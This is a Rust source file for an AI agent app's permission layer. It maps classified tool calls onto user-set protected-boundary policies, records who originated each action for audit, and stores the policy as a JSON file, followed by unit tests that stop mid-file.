//! SEC-POLICY-001B: protected-boundary policy routing.
//!
//! The classifier (SEC-CLASSIFY-001A, `protected_boundary.rs`) decides what a
//! tool call *means*: ordinary, a precise protected boundary, or the one true
//! hard deny. This module is the user-policy layer that sits on top of that
//! output and decides what *action* applies to a protected boundary.
//!
//! Every configurable protected boundary supports exactly four states:
//!
//!   * `prompt`        — ask permission (the default for every boundary),
//!   * `always_allow`  — allow without prompting,
//!   * `read_only`     — allow read/list/search only; prompt on mutation/unknown,
//!   * `always_deny`   — deny without prompting.
//!
//! One thing is *not* configurable: agent-originated mutation of the permission
//! / classifier / gate authority. That is hard-denied by the classifier and can
//! never be relaxed here, not even by a custom allow entry. Read-only policy may
//! still apply to readable state, but writing an authority path is hard-deny.
//!
//! Routing is a pure function (`route_action`) so it is unit-testable without
//! Tauri. The runtime wiring lives in `tools.rs`; persistence is a small JSON
//! file under `config/` whose name (`protected-boundary-policy.json`) is itself
//! a hard-deny target, so the agent cannot rewrite its own policy.

use crate::autonomous::AutonomousMode;
use crate::{
    commands::{CommandError, CommandResult},
    paths::CodeDwellerPaths,
    protected_boundary::{self, ClassifiedAction},
};
use crate::permission_registry::{self as registry, PermissionKind};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::{collections::BTreeMap, fs, path::PathBuf};
use tauri::State;

/// SEC-ORIGIN-001: the provenance of a tool call — *who* initiated or authorized
/// it. The classifier (`protected_boundary.rs`) decides *what* an action means;
/// this decides *who* asked for it. The two are deliberately separate: a soul
/// file write is the same protected boundary whether a person or the agent asked
/// for it, but the same boundary must be routed and audited differently by
/// origin. This is the single origin system for the backend; do not add another.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum ActionOrigin {
    /// Direct user UI action: a fresh human gesture in the app initiated this.
    UserUi,
    /// User-approved typed broker action: the user explicitly approved this exact
    /// action through the permission broker.
    UserApprovedBroker,
    /// Agent/tool subprocess action: a model-driven call running under per-action
    /// approval (manual mode), with no fresh user gesture.
    AgentSubprocess,
    /// Autonomous/pre-approved agent action: an agent path running under
    /// autonomous or standing pre-approval, with no fresh user gesture.
    AutonomousPreapproved,
}

impl Default for ActionOrigin {
    /// Fail safe: when provenance is unknown, treat the action as agent-driven
    /// (the more restricted persistence path) — never as a user gesture.
    fn default() -> Self {
        Self::AgentSubprocess
    }
}

impl ActionOrigin {
    /// Stable audit string. Matches the `kebab-case` serde representation so the
    /// value is identical whether it is serialized or emitted in an event.
    pub fn as_str(self) -> &'static str {
        match self {
            Self::UserUi => "user-ui",
            Self::UserApprovedBroker => "user-approved-broker",
            Self::AgentSubprocess => "agent-subprocess",
            Self::AutonomousPreapproved => "autonomous-preapproved",
        }
    }

    /// True when a fresh human gesture authorized this action: a direct UI action
    /// or an explicit broker approval.
    pub fn is_user_originated(self) -> bool {
        matches!(self, Self::UserUi | Self::UserApprovedBroker)
    }

    /// True when an agent path (model-driven, autonomous, or standing
    /// pre-approval) initiated this action without a fresh user gesture.
    pub fn is_agent_originated(self) -> bool {
        !self.is_user_originated()
    }

    /// Resolve the effective origin from an optional caller-declared origin, the
    /// resolved autonomous mode, and whether the user explicitly granted this
    /// specific call. A caller-declared origin always wins (the caller knows the
    /// entry channel); otherwise an explicit user grant is a broker approval, and
    /// the agent path is split by mode for finer audit granularity. Both agent
    /// variants are `is_agent_originated`, so the persistence routing decision is
    /// stable regardless of which one this picks.
    pub fn resolve(
        declared: Option<ActionOrigin>,
        mode: AutonomousMode,
        explicit_user_grant: bool,
    ) -> ActionOrigin {
        if let Some(origin) = declared {
            return origin;
        }
        if explicit_user_grant {
            return ActionOrigin::UserApprovedBroker;
        }
        match mode {
            AutonomousMode::Autonomous | AutonomousMode::Fafo => {
                ActionOrigin::AutonomousPreapproved
            }
            AutonomousMode::Manual => ActionOrigin::AgentSubprocess,
        }
    }
}

/// The four configurable policy states. `Prompt` is the default everywhere.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ProtectedPolicy {
    Prompt,
    AlwaysAllow,
    ReadOnly,
    AlwaysDeny,
}

impl Default for ProtectedPolicy {
    fn default() -> Self {
        Self::Prompt
    }
}

impl ProtectedPolicy {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Prompt => "prompt",
            Self::AlwaysAllow => "always_allow",
            Self::ReadOnly => "read_only",
            Self::AlwaysDeny => "always_deny",
        }
    }

    /// User-facing label for settings UI.
    pub fn label(self) -> &'static str {
        match self {
            Self::Prompt => "Prompt for permission",
            Self::AlwaysAllow => "Always allow",
            Self::ReadOnly => "Read only",
            Self::AlwaysDeny => "Always deny",
        }
    }
}

/// Whether a custom protected entry matches a single file or a folder subtree.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CustomKind {
    File,
    Folder,
}

/// A user-defined protected file/folder entry.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CustomProtectedEntry {
    pub id: String,
    pub path: String,
    pub kind: CustomKind,
    pub policy: ProtectedPolicy,
}

/// Persisted policy configuration. Built-in categories default to `prompt` when
/// absent from the map, so an empty configuration means "prompt for every boundary".
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProtectedPolicyConfig {
    #[serde(default)]
    pub builtins: BTreeMap<String, ProtectedPolicy>,
    #[serde(default)]
    pub custom: Vec<CustomProtectedEntry>,
}

impl ProtectedPolicyConfig {
    /// Effective policy for a built-in category key (default `prompt`).
    fn builtin(&self, key: &str) -> ProtectedPolicy {
        self.builtins.get(key).copied().unwrap_or_else(|| {
            // FAFO explicitly opts into no-interruption execution. These two
            // choices are consulted ONLY for a session actually in FAFO.
            if matches!(key, registry::FAFO_PROGRAM_APPROVAL | registry::FAFO_APPROVED_PROGRAM_RUN) {
                ProtectedPolicy::AlwaysAllow
            } else {
                ProtectedPolicy::Prompt
            }
        })
    }
}

/// Built-in protected-boundary categories and their user-facing labels. These
/// reuse the classifier's canonical boundaries; no new user-facing jargon.
///
/// Security/runtime gate state that mutates permission/classifier/gate authority
/// is intentionally absent: it is hard-deny, not configurable.
/// Map a classifier `matched_boundary` onto a configurable built-in category.
/// Returns `None` for boundaries that are not configurable here.
/// The canonical registry identity of a classifier boundary slug. This is the
/// single mapping from the hyphenated `matched_boundary` the classifier emits
/// to the snake_case registry key, and it is what policy lookup and grant
/// display must both resolve through — a protected grant key carries the slug,
/// never the registry key.
pub(crate) fn builtin_key_for(matched_boundary: &str) -> Option<&'static str> {
    match matched_boundary {
        "app-boot" | "app-soul" => Some(registry::SOULS_BOOT),
        "app-session" | "app-log" => Some(registry::SESSIONS_AUDIT),
        "app-config-authority" | "app-protected-path" | "messaging-bridge" => Some(registry::CODE_DWELLER_CONFIG),
        "secret-vault" => Some(registry::CREDENTIALS_SECRETS),
        "host-persistence" => Some(registry::HOST_PERSISTENCE),
        "os-destructive" => Some(registry::OS_DESTRUCTIVE),
        "unknown-command" => Some(registry::UNKNOWN_EXECUTION),
        "external-irreversible" => Some(registry::EXTERNAL_IRREVERSIBLE),
        "arbitrary-code-evaluation" => Some(registry::ARBITRARY_CODE_EVALUATION),
        "uncontained-execution" => Some(registry::UNCONTAINED_EXECUTION),
        _ => None,
    }
}

/// Final routing decision for a single tool call.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum PolicyDecision {
    Prompt,
    Allow,
    Deny,
}

/// Audit/event metadata describing how a tool call was routed. Mirrors the
/// conceptual event fields in the SEC-POLICY-001B spec.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PolicyRouting {
    pub action_class: String,
    pub protected_boundary: bool,
    pub hard_deny: bool,
    /// SEC-ORIGIN-001: the provenance of the request (`ActionOrigin::as_str`).
    /// Carried on every emitted permission/action record so a user gesture and an
    /// agent path are always distinguishable in logs/audit.
    pub origin: String,
    /// One of `prompt`/`always_allow`/`read_only`/`always_deny`/`hard_deny`, or
    /// `None` for ordinary non-protected actions governed by the normal gate.
    pub protected_policy: Option<String>,
    pub policy_decision: PolicyDecision,
    pub mode: String,
    pub matched_boundary: Option<String>,
    pub user_facing_title: Option<String>,
    pub user_facing_risk: Option<String>,
}

/// The read/list/search tools that `read_only` allows without a prompt.
pub fn is_read_operation(tool_name: &str) -> bool {
    matches!(
        tool_name,
        "read_file"
            | "read_file_range"
            | "read_around_match"
            | "list_directory"
            | "search_files"
            | "read_json"
            | "search_large_file"
            | "read_large_file_range"
    )
}

/// Apply a resolved policy to an operation, honouring read-only semantics.
///
/// `is_read` is true when the operation only reads/inspects the target. It comes
/// either from a read tool name or from the classifier (a protected read reached
/// through a `run_command` shell wrapper, where the tool name is `run_command`).
fn decide(policy: ProtectedPolicy, is_read: bool) -> PolicyDecision {
    match policy {
        ProtectedPolicy::AlwaysAllow => PolicyDecision::Allow,
        ProtectedPolicy::AlwaysDeny => PolicyDecision::Deny,
        ProtectedPolicy::Prompt => PolicyDecision::Prompt,
        // Reads pass; any mutation / unknown effect is never silently allowed.
        ProtectedPolicy::ReadOnly => {
            if is_read {
                PolicyDecision::Allow
            } else {
                PolicyDecision::Prompt
            }
        }
    }
}

/// Resolve the effective policy for a tool call that is governed by a protected
/// boundary or a custom path entry. Returns the policy plus a stable label for
/// the boundary that matched (`custom:<id>` or `builtin:<key>`).
fn resolve_policy(
    classified: &ClassifiedAction,
    config: &ProtectedPolicyConfig,
    paths: &CodeDwellerPaths,
) -> Option<(ProtectedPolicy, String)> {
    // 1. A custom file/folder entry wins over built-in categories. Classification
    //    already resolved the operation's filesystem targets; reuse those exact
    //    paths here instead of re-parsing tool-specific raw arguments.
    if let Some(entry) = best_custom_match(&config.custom, &classified.resolved_paths, paths) {
        return Some((entry.policy, format!("custom:{}", entry.id)));
    }
    // 2. Otherwise, a classifier protected boundary maps to a built-in category.
    if classified.protected_boundary {
        if let Some(matched) = classified.matched_boundary.as_deref() {
            if let Some(key) = builtin_key_for(matched) {
                return Some((config.builtin(key), format!("builtin:{key}")));
            }
        }
        // Protected but uncategorised: fall back to the default (prompt).
        return Some((
            ProtectedPolicy::default(),
            classified
                .matched_boundary
                .clone()
                .unwrap_or_else(|| "protected".to_string()),
        ));
    }
    None
}

/// Resolve the effective custom entry across every classified filesystem target.
/// The most specific entry still wins for each individual target; when one
/// operation touches multiple targets, the strictest effective policy wins.
fn best_custom_match<'a>(
    entries: &'a [CustomProtectedEntry],
    targets: &[String],
    paths: &CodeDwellerPaths,
) -> Option<&'a CustomProtectedEntry> {
    targets
        .iter()
        .filter_map(|target| {
            entries
                .iter()
                .filter(|entry| custom_matches(entry, target, paths))
                .max_by_key(|entry| normalized_entry_path(&entry.path, paths).len())
        })
        .max_by_key(|entry| {
            (
                policy_rank(entry.policy),
                normalized_entry_path(&entry.path, paths).len(),
            )
        })
}

/// True when a custom entry covers `target` (canonicalized): a file entry only
/// matches that exact file; a folder entry matches itself and any descendant.
fn custom_matches(entry: &CustomProtectedEntry, target: &str, paths: &CodeDwellerPaths) -> bool {
    let entry_path = normalized_entry_path(&entry.path, paths);
    match entry.kind {
        CustomKind::File => target == entry_path,
        CustomKind::Folder => crate::path_safety::is_within(target, &entry_path),
    }
}

fn normalized_entry_path(raw: &str, paths: &CodeDwellerPaths) -> String {
    protected_boundary::resolve_target(raw, paths)
}

/// Route a classified tool call through the protected-boundary policy layer.
///
/// `ordinary_decision` is what the normal/autonomous gate already decided for an
/// ordinary, non-protected action; it is passed through unchanged when no
/// protected boundary or custom entry governs the call. Protected boundaries and
/// custom entries override it. The hard deny is absolute and overrides every
/// policy, including a custom allow.
pub fn route_action(
    classified: &ClassifiedAction,
    tool_name: &str,
    _args: &BTreeMap<String, Value>,
    mode: AutonomousMode,
    origin: ActionOrigin,
    config: &ProtectedPolicyConfig,
    paths: &CodeDwellerPaths,
    ordinary_decision: PolicyDecision,
) -> PolicyRouting {
    let base = |protected_policy: Option<String>,
                policy_decision: PolicyDecision,
                matched: Option<String>| PolicyRouting {
        action_class: classified.action_class.clone(),
        protected_boundary: classified.protected_boundary,
        hard_deny: classified.hard_deny,
        origin: origin.as_str().to_string(),
        protected_policy,
        policy_decision,
        mode: mode.as_str().to_string(),
        matched_boundary: matched,
        user_facing_title: Some(classified.user_facing_title.clone()),
        user_facing_risk: Some(classified.user_facing_risk.clone()),
    };

    // The one true hard deny overrides every policy and is never configurable.
    if classified.hard_deny {
        return base(
            Some("hard_deny".to_string()),
            PolicyDecision::Deny,
            classified.matched_boundary.clone(),
        );
    }

    // SEC-MODE-001: the protected-boundary policy is a standing-authority overlay
    // for Autonomous and FAFO modes only. Manual (Ask Permission) mode already
    // prompts every action through the gate; applying policy auto-allows here would
    // bypass per-action prompts. Pass ordinary_decision through unchanged, but
    // preserve the classifier's matched_boundary in the friendly format so audit
    // records are consistent across modes.
    if mode == AutonomousMode::Manual {
        if let Some((policy, matched)) = resolve_policy(classified, config, paths) {
            let decision = if policy == ProtectedPolicy::AlwaysDeny {
                PolicyDecision::Deny
            } else {
                // Manual mode still requires its ordinary per-operation prompt;
                // a boundary Allow/ReadOnly never bypasses that prompt.
                ordinary_decision
            };
            return base(Some(policy.as_str().to_string()), decision, Some(matched));
        }
        return base(None, ordinary_decision, classified.matched_boundary.clone());
    }

    // A read either through a read tool name or signalled by the classifier (a
    // protected read reached via a `run_command` shell wrapper).
    let is_read = is_read_operation(tool_name) || classified.is_read;

    match resolve_policy(classified, config, paths) {
        Some((policy, matched)) => {
            // Residual payload uncertainty is a review guard, not a standing
            // protected-action category. FAFO deliberately accepts that ordinary
            // Run without classifier pre-read/prompt overhead. A custom protected
            // path still wins because its resolved label is `custom:<id>`.
            if mode == AutonomousMode::Fafo
                && classified.matched_boundary.as_deref() == Some("unresolved-execution-effects")
                && matched == "unresolved-execution-effects"
            {
                return base(None, ordinary_decision, classified.matched_boundary.clone());
            }
            let mut decision = decide(policy, is_read);            if decision == PolicyDecision::Allow {
                // A protected policy grants only the special boundary. The
                // ordinary capability must independently allow the operation.
                decision = ordinary_decision;
            }
            // SEC-ORIGIN-001: agent-originated host persistence must not be
            // silently allowed by a standing `host_persistence` policy. Routing it
            // to review keeps the agent path and the user path from collapsing
            // into the same allow. User-originated persistence still follows the
            // configured policy. This is scoped to the built-in host_persistence
            // category only; the typed persistence broker is a later phase.
            if matched == "builtin:host_persistence"
                && origin.is_agent_originated()
                && decision == PolicyDecision::Allow
            {
                decision = PolicyDecision::Prompt;
            }
            let mut routing = base(Some(policy.as_str().to_string()), decision, Some(matched));
            // A custom entry can mark a normally-ordinary path as a boundary.
            routing.protected_boundary = true;
            routing
        }
        // Ordinary, non-protected, no custom match: keep normal gate behaviour.
        None => base(None, ordinary_decision, classified.matched_boundary.clone()),
    }
}

// --- persistence ------------------------------------------------------------

fn policy_path(paths: &CodeDwellerPaths) -> PathBuf {
    paths.config.join("protected-boundary-policy.json")
}

/// Only a missing policy file uses first-run defaults. Unreadable or malformed
/// policy is an authority failure; preserve it and stop before routing or writes.
/// Successfully parsed configurations retain the existing migration/sanitization.
pub fn read_config(paths: &CodeDwellerPaths) -> CommandResult<ProtectedPolicyConfig> {
    let body = match fs::read_to_string(policy_path(paths)) {
        Ok(body) => body,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            return Ok(ProtectedPolicyConfig::default());
        }
        Err(error) => {
            return Err(CommandError::PermissionFailed(format!("read protected policy: {error}")));
        }
    };
    // Policy files are objects. Serde's struct sequence form would otherwise
    // accept an empty array as a default config, erasing persisted authority.
    let mut config = serde_json::from_str::<serde_json::Map<String, Value>>(&body)
        .and_then(|object| serde_json::from_value::<ProtectedPolicyConfig>(Value::Object(object)))
        .map_err(|error| CommandError::PermissionFailed(format!("parse protected policy: {error}")))?;
    let old_builtins = config.builtins.clone();
    let old = &old_builtins;
    let merged = |new_key: &str, legacy_keys: &[&str]| {
        old.get(new_key).copied().unwrap_or_else(|| {
            legacy_keys.iter().map(|key| old.get(*key).copied().unwrap_or_default())
                .max_by_key(|policy| policy_rank(*policy)).unwrap_or_default()
        })
    };
    let mut migrated = BTreeMap::new();
    for (key, legacy) in [
        (registry::CODE_DWELLER_CONFIG, &["app_config", "messaging_bridge"][..]),
        (registry::CREDENTIALS_SECRETS, &["secret", "messaging_bridge"][..]),
        (registry::SOULS_BOOT, &["soul_boot"][..]),
        (registry::SESSIONS_AUDIT, &["session_log"][..]),
        (registry::HOST_PERSISTENCE, &["host_persistence"][..]),
        (registry::OS_DESTRUCTIVE, &["os_destructive"][..]),
        (registry::UNKNOWN_EXECUTION, &["unknown_command"][..]),
        (registry::EXTERNAL_IRREVERSIBLE, &["external_irreversible"][..]),
        (registry::ARBITRARY_CODE_EVALUATION, &["arbitrary_code_evaluation"][..]),
        (registry::UNCONTAINED_EXECUTION, &[][..]),
        (registry::FAFO_PROGRAM_APPROVAL, &[][..]),
        (registry::FAFO_APPROVED_PROGRAM_RUN, &[][..]),
    ] {
        let mut policy = merged(key, legacy);
        if registry::is_protected_action(key) && policy == ProtectedPolicy::ReadOnly {
            policy = ProtectedPolicy::Prompt;
        }
        if policy != ProtectedPolicy::Prompt || old.contains_key(key) || legacy.iter().any(|old_key| old.contains_key(*old_key)) {
            migrated.insert(key.to_string(), policy);
        }
    }
    config.builtins = migrated;
    if config.builtins != old_builtins {
        write_config(paths, &config)?;
    }
    Ok(config)
}

fn policy_rank(policy: ProtectedPolicy) -> u8 {
    match policy {
        ProtectedPolicy::AlwaysAllow => 0,
        ProtectedPolicy::ReadOnly => 1,
        ProtectedPolicy::Prompt => 2,
        ProtectedPolicy::AlwaysDeny => 3,
    }
}

/// SEC-PERSIST-001: the configured `host_persistence` policy. The typed
/// persistence broker (`host_persistence.rs`) reads it through this accessor so it
/// applies the same user-configured policy the protected-boundary layer would,
/// without duplicating the built-in key or the default (`prompt`).
pub fn host_persistence_policy(paths: &CodeDwellerPaths) -> CommandResult<ProtectedPolicy> {
    Ok(read_config(paths)?.builtin("host_persistence"))
}

/// FAFO-only executable airlock action. Ordinary/manual modes still use Flint's
/// existing approval semantics and never consult the FAFO override.
pub(crate) fn fafo_program_policy(
    paths: &CodeDwellerPaths,
    key: &str,
) -> CommandResult<ProtectedPolicy> {
    if !matches!(key, registry::FAFO_PROGRAM_APPROVAL | registry::FAFO_APPROVED_PROGRAM_RUN) {
        return Err(CommandError::PermissionFailed("unknown FAFO program policy".into()));
    }
    Ok(read_config(paths)?.builtin(key))
}

fn write_config(paths: &CodeDwellerPaths, config: &ProtectedPolicyConfig) -> CommandResult<()> {
    let path = policy_path(paths);
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|error| {
            CommandError::PermissionFailed(format!("create policy dir: {error}"))
        })?;
    }
    let tmp = path.with_extension("json.tmp");
    fs::write(
        &tmp,
        serde_json::to_vec_pretty(config).map_err(|error| {
            CommandError::PermissionFailed(format!("serialize protected policy: {error}"))
        })?,
    )
    .map_err(|error| CommandError::PermissionFailed(format!("write protected policy: {error}")))?;
    fs::rename(&tmp, &path).map_err(|error| {
        CommandError::PermissionFailed(format!("commit protected policy: {error}"))
    })
}

// --- view types / commands --------------------------------------------------

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct BuiltinBoundaryView {
    pub key: String,
    pub label: String,
    pub policy: ProtectedPolicy,
    pub kind: PermissionKind,
    pub description: String,
    pub valid_policies: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PolicyStateView {
    /// The four selectable states, with stable value + label, for settings UI.
    pub states: Vec<PolicyStateOption>,
    pub builtins: Vec<BuiltinBoundaryView>,
    pub custom: Vec<CustomProtectedEntry>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PolicyStateOption {
    pub value: String,
    pub label: String,
}

fn state_options() -> Vec<PolicyStateOption> {
    [
        ProtectedPolicy::Prompt,
        ProtectedPolicy::AlwaysAllow,
        ProtectedPolicy::ReadOnly,
        ProtectedPolicy::AlwaysDeny,
    ]
    .into_iter()
    .map(|policy| PolicyStateOption {
        value: policy.as_str().to_string(),
        label: policy.label().to_string(),
    })
    .collect()
}

fn build_view(config: &ProtectedPolicyConfig) -> PolicyStateView {
    PolicyStateView {
        states: state_options(),
        builtins: registry::PROTECTED_LOCATIONS
            .iter()
            .chain(registry::PROTECTED_ACTIONS)
            .map(|definition| BuiltinBoundaryView {
                key: definition.key.to_string(),
                label: definition.label.to_string(),
                policy: config.builtin(definition.key),
                kind: definition.kind,
                description: definition.description.to_string(),
                valid_policies: definition.valid_policies.iter().map(|value| (*value).to_string()).collect(),
            })
            .collect(),
        custom: config.custom.clone(),
    }
}

#[tauri::command]
pub fn protected_policy_get_state(
    paths: State<'_, CodeDwellerPaths>,
) -> CommandResult<PolicyStateView> {
    Ok(build_view(&read_config(paths.inner())?))
}

#[tauri::command]
pub fn protected_policy_set_builtin(
    paths: State<'_, CodeDwellerPaths>,
    key: String,
    policy: ProtectedPolicy,
) -> CommandResult<PolicyStateView> {
    set_builtin(paths.inner(), key, policy)
}

fn set_builtin(
    paths: &CodeDwellerPaths,
    key: String,
    policy: ProtectedPolicy,
) -> CommandResult<PolicyStateView> {
    let Some(definition) = registry::protected(&key) else {
        return Err(CommandError::PermissionFailed(format!(
            "unknown protected boundary: {key}"
        )));
    };
    if !definition.valid_policies.contains(&policy.as_str()) {
        return Err(CommandError::PermissionFailed(format!("policy {} is invalid for {key}", policy.as_str())));
    }
    let mut config = read_config(paths)?;
    config.builtins.insert(key, policy);
    write_config(paths, &config)?;
    Ok(build_view(&config))
}

#[tauri::command]
pub fn protected_policy_set_custom_entries(
    paths: State<'_, CodeDwellerPaths>,
    entries: Vec<CustomProtectedEntry>,
) -> CommandResult<PolicyStateView> {
    set_custom_entries(paths.inner(), entries)
}

fn set_custom_entries(
    paths: &CodeDwellerPaths,
    entries: Vec<CustomProtectedEntry>,
) -> CommandResult<PolicyStateView> {
    let mut config = read_config(paths)?;
    config.custom = entries
        .into_iter()
        .filter(|entry| !entry.id.trim().is_empty() && !entry.path.trim().is_empty())
        .collect();
    write_config(paths, &config)?;
    Ok(build_view(&config))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::protected_boundary::classify_action;
    use serde_json::json;
    use std::path::PathBuf;

    #[test]
    fn fafo_program_policy_defaults_and_overrides_are_independent_action_choices() {
        let mut config = ProtectedPolicyConfig::default();
        for key in [
            registry::FAFO_PROGRAM_APPROVAL,
            registry::FAFO_APPROVED_PROGRAM_RUN,
        ] {
            assert_eq!(config.builtin(key), ProtectedPolicy::AlwaysAllow);
            let definition = registry::protected(key).expect("FAFO program setting is visible");
            assert!(matches!(definition.kind, registry::PermissionKind::ProtectedAction));
            assert_eq!(definition.valid_policies, &["always_allow", "prompt", "always_deny"]);
        }
        config.builtins.insert(registry::FAFO_PROGRAM_APPROVAL.into(), ProtectedPolicy::AlwaysDeny);
        config.builtins.insert(registry::FAFO_APPROVED_PROGRAM_RUN.into(), ProtectedPolicy::Prompt);
        assert_eq!(config.builtin(registry::FAFO_PROGRAM_APPROVAL), ProtectedPolicy::AlwaysDeny);
        assert_eq!(config.builtin(registry::FAFO_APPROVED_PROGRAM_RUN), ProtectedPolicy::Prompt);
        assert_eq!(config.builtin(registry::HOST_PERSISTENCE), ProtectedPolicy::Prompt);
    }

    /// In real usage the autonomous gate always returns `prompt_required = true`
    /// for Manual mode, so the ordinary_decision passed to `route_action` is
    /// Prompt. Autonomous/FAFO may pre-approve ordinary actions (Allow). This
    /// helper mirrors that so unit tests exercise accurate inputs.
    fn ordinary_for_mode(mode: AutonomousMode) -> PolicyDecision {
        match mode {
            AutonomousMode::Manual => PolicyDecision::Prompt,
            _ => PolicyDecision::Allow,
        }
    }

    fn test_paths() -> CodeDwellerPaths {
        let data_root = PathBuf::from("C:\\cd-test\\appdata");
        let source_root = PathBuf::from("C:\\cd-test\\project");
        CodeDwellerPaths::from_roots(data_root, "test".to_string(), source_root)
    }

    fn write_args(path: &str) -> BTreeMap<String, Value> {
        let mut args = BTreeMap::new();
        args.insert("path".to_string(), json!(path));
        args
    }

    fn read_args(path: &str) -> BTreeMap<String, Value> {
        write_args(path)
    }

    fn command_args(command: &str) -> BTreeMap<String, Value> {
        let mut args = BTreeMap::new();
        args.insert("command".to_string(), json!(command));
        args
    }

    /// Route a write to a soul/boot path (a built-in protected boundary).
    /// Existing routing tests are origin-agnostic, so they default to an
    /// agent-originated request (the historical, more-restricted behaviour).
    fn route_soul_write(config: &ProtectedPolicyConfig, mode: AutonomousMode) -> PolicyRouting {
        route_soul_write_as(config, mode, ActionOrigin::AgentSubprocess)
    }

    /// Origin-parametrized variant of [`route_soul_write`] for the SEC-ORIGIN-001
    /// tests that assert the routing record carries the requesting origin.
    fn route_soul_write_as(
        config: &ProtectedPolicyConfig,
        mode: AutonomousMode,
        origin: ActionOrigin,
    ) -> PolicyRouting {
        let paths = test_paths();
        let target = paths.cavemen.join("alice.soul");
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, &paths);
        route_action(
            &classified,
            "write_file",
            &args,
            mode,
            origin,
            config,
            &paths,
            ordinary_for_mode(mode),
        )
    }

    fn config_with_builtin(key: &str, policy: ProtectedPolicy) -> ProtectedPolicyConfig {
        let mut config = ProtectedPolicyConfig::default();
        config.builtins.insert(key.to_string(), policy);
        config
    }

    fn persisted_paths(root: &std::path::Path) -> CodeDwellerPaths {
        CodeDwellerPaths::from_roots(
            root.join("appdata"), "test".to_string(), root.join("project"),
        )
    }

    fn route_persisted(
        paths: &CodeDwellerPaths,
        target: &std::path::Path,
        mode: AutonomousMode,
    ) -> CommandResult<PolicyRouting> {
        let config = read_config(paths)?;
        let args = write_args(&target.to_string_lossy());
        let classified = classify_action("write_file", &args, paths);
        Ok(route_action(
            &classified,
            "write_file",
            &args,
            mode,
            ActionOrigin::AutonomousPreapproved,
            &config,
            paths,
            ordinary_for_mode(mode),
        ))
    }

    #[test]
    fn missing_policy_keeps_first_run_defaults_and_routing() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        let config = read_config(&paths).unwrap();
        assert!(config.builtins.is_empty());
        assert!(config.custom.is_empty());
        assert!(build_view(&config).builtins.iter().all(|entry| {
            if matches!(entry.key.as_str(), registry::FAFO_PROGRAM_APPROVAL | registry::FAFO_APPROVED_PROGRAM_RUN) {
                entry.policy == ProtectedPolicy::AlwaysAllow
            } else {
                entry.policy == ProtectedPolicy::Prompt
            }
        }));
        for mode in [AutonomousMode::Manual, AutonomousMode::Autonomous, AutonomousMode::Fafo] {
            let ordinary = route_persisted(&paths, &paths.source_root.join("notes.txt"), mode).unwrap();
            assert_eq!(ordinary.policy_decision, ordinary_for_mode(mode));
            let builtin = route_persisted(&paths, &paths.cavemen.join("alice.soul"), mode).unwrap();
            assert_eq!(builtin.policy_decision, PolicyDecision::Prompt);
        }
        assert!(!policy_path(&paths).exists(), "a read must not create first-run policy");
    }

    #[test]
    fn valid_persisted_policy_preserves_builtins_and_custom_entries() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        set_builtin(&paths, registry::SOULS_BOOT.to_string(), ProtectedPolicy::AlwaysDeny).unwrap();
        set_builtin(&paths, registry::HOST_PERSISTENCE.to_string(), ProtectedPolicy::AlwaysDeny).unwrap();
        let entries = vec![CustomProtectedEntry {
            id: "private".to_string(),
            path: paths.source_root.join("private").to_string_lossy().to_string(),
            kind: CustomKind::Folder,
            policy: ProtectedPolicy::AlwaysDeny,
        }];
        set_custom_entries(&paths, entries.clone()).unwrap();
        let before = fs::read(policy_path(&paths)).unwrap();
        let loaded = read_config(&paths).unwrap();
        assert_eq!(loaded.builtin(registry::SOULS_BOOT), ProtectedPolicy::AlwaysDeny);
        assert_eq!(loaded.builtin(registry::HOST_PERSISTENCE), ProtectedPolicy::AlwaysDeny);
        assert_eq!(loaded.custom, entries);
        assert_eq!(host_persistence_policy(&paths).unwrap(), ProtectedPolicy::AlwaysDeny);
        assert_eq!(fs::read(policy_path(&paths)).unwrap(), before);
    }

    #[test]
    fn every_registered_protected_policy_survives_reload() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        let definitions = registry::PROTECTED_LOCATIONS.iter().chain(registry::PROTECTED_ACTIONS);
        for definition in definitions {
            let view = set_builtin(&paths, definition.key.to_string(), ProtectedPolicy::AlwaysDeny).unwrap();
            assert_eq!(
                view.builtins.iter().find(|entry| entry.key == definition.key).unwrap().policy,
                ProtectedPolicy::AlwaysDeny,
                "setting {} must immediately reflect the selected policy",
                definition.key,
            );
        }
        let reloaded = read_config(&paths).unwrap();
        for definition in registry::PROTECTED_LOCATIONS.iter().chain(registry::PROTECTED_ACTIONS) {
            assert_eq!(
                reloaded.builtin(definition.key),
                ProtectedPolicy::AlwaysDeny,
                "setting {} must survive a restart",
                definition.key,
            );
        }
    }

    #[test]
    fn valid_empty_object_policy_keeps_supported_field_defaults() {
        let temp = tempfile::tempdir().unwrap();
        let paths = persisted_paths(temp.path());
        fs::create_dir_all(&paths.config).unwrap();
        fs::write(policy_path(&paths), b"{}").unwrap();
        let config = read_config(&paths).unwrap();
        assert!(config.builtins.is_empty());
        assert!(config.custom.is_empty());
        assert_eq!(config.builtin(registry::SOULS_BOOT), ProtectedPolicy::Prompt);
        assert_eq!(fs::read(policy_path(&paths)).unwrap(), b"{}");
    }

    #[test]
